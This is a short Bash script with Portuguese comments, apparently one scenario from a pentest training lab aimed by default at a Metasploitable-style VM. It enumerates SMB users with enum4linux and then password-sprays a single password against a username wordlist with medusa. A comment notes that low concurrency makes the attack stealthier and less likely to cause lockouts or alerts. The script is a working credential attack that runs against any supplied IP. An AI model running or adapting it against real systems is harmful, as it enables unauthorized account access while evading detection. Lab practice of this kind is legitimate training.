#!/usr/bin/env bash
# Cenário 3 - Password spraying em SMB (uma senha para muitos usuários) + enumeração
# Uso: ./smb_spray.sh [IP_ALVO] [SENHA]
set -euo pipefail

ALVO="${1:-192.168.56.102}"
SENHA="${2:-msfadmin}"
USERS="wordlists/users.txt"

echo "[*] Passo 1 - Enumerando usuários via SMB em ${ALVO}"
enum4linux -U "${ALVO}" || true

echo "[*] Passo 2 - Password spraying: senha '${SENHA}' contra ${USERS}"
medusa -h "${ALVO}" -U "${USERS}" -p "${SENHA}" -M smbnt -t 1
# -t 1 -> baixa concorrência, mais discreto (menos chance de bloqueio/alerta)
